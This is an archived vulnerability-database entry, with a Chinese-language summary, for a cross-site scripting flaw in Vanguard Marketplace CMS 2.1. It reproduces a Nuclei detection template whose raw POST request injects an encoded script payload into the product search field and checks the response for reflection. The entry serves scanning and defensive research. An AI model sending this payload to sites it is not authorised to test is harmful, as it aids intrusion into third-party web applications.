---
title: 'vanguard-post-xss: Vanguard Marketplace CMS 2.1 - Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Vanguard Marketplace CMS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/vanguard-post-xss.yaml
biupoc_url: https://poc.biu.life/ti/e3PcP0M8eh5sLqkca452ZYZwp7EC2YOHjn0duDoVJ2FjffGA2bOodHn9oAsMKkqNKV65_IG95QY8w-8XCNTpiyvKtoHxsBYo6z3Ao_qQi7C3DkcUWX_g9OE
references:
- https://www.exploit-db.com/exploits/50491
- https://sploitus.com/exploit?id=1337DAY-ID-36994
- https://wpscan.com/vulnerability/7615801d-f399-4dc7-bb0b-41877c8cbb3b/
- https://s4e.io/tools/vanguard-marketplace-cms-cross-site-scripting
- https://cxsecurity.com/issue/WLB-2020040032
- https://sploitus.com/exploit?id=WPEX-ID:7615801D-F399-4DC7-BB0B-41877C8CBB3B
- https://seguridadwp.es/vulnerabilidades-wp/2020/04/cve-2020-15537-vanguard-xss-de61c1c8
---

# vanguard-post-xss: Vanguard Marketplace CMS 2.1 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/e3PcP0M8eh5sLqkca452ZYZwp7EC2YOHjn0duDoVJ2FjffGA2bOodHn9oAsMKkqNKV65_IG95QY8w-8XCNTpiyvKtoHxsBYo6z3Ao_qQi7C3DkcUWX_g9OE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Vanguard Marketplace CMS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Vanguard Marketplace CMS 2.1 contains a cross-site scripting vulnerability in the message and product title tags and in the product search box.

## PoC

```yaml
id: vanguard-post-xss

info:
  name: Vanguard Marketplace CMS 2.1 - Cross-Site Scripting
  author: ImNightmaree
  severity: high
  description: Vanguard Marketplace CMS 2.1 contains a cross-site scripting vulnerability in the message and product title tags and in the product search box.
  reference:
    - https://packetstormsecurity.com/files/157099/Vanguard-2.1-Cross-Site-Scripting.html
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N
    cvss-score: 7.2
    cwe-id: CWE-79
  metadata:
    max-request: 1
  tags: vanguard,xss,packetstorm,vuln

http:
  - raw:
      - |
        POST /search HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        phps_query=%3C%2Fscript%3E%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "</script><script>alert(document.domain)</script>"
        part: body

      - type: word
        part: header
        words:
          - text/html

      - type: status
        status:
          - 200
# digest: 4a0a0047304502205433fa0a41ce22ee20b4954836f06554c2a5eee31a4b3633f0cfdbc85ae87dc30221008f23d9c87f152382bf3c184ddba925ace35c47e67e05f0e776679b1f91fc806b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_vanguard-post-xss-vanguard-marketplace-cms-2-1-cross-site-scripting.yaml`](../../pocs/2025/2025_vanguard-post-xss-vanguard-marketplace-cms-2-1-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/vanguard-post-xss.yaml
- https://www.exploit-db.com/exploits/50491
- https://sploitus.com/exploit?id=1337DAY-ID-36994
- https://wpscan.com/vulnerability/7615801d-f399-4dc7-bb0b-41877c8cbb3b/
- https://s4e.io/tools/vanguard-marketplace-cms-cross-site-scripting
- https://cxsecurity.com/issue/WLB-2020040032
- https://sploitus.com/exploit?id=WPEX-ID:7615801D-F399-4DC7-BB0B-41877C8CBB3B
- https://seguridadwp.es/vulnerabilidades-wp/2020/04/cve-2020-15537-vanguard-xss-de61c1c8
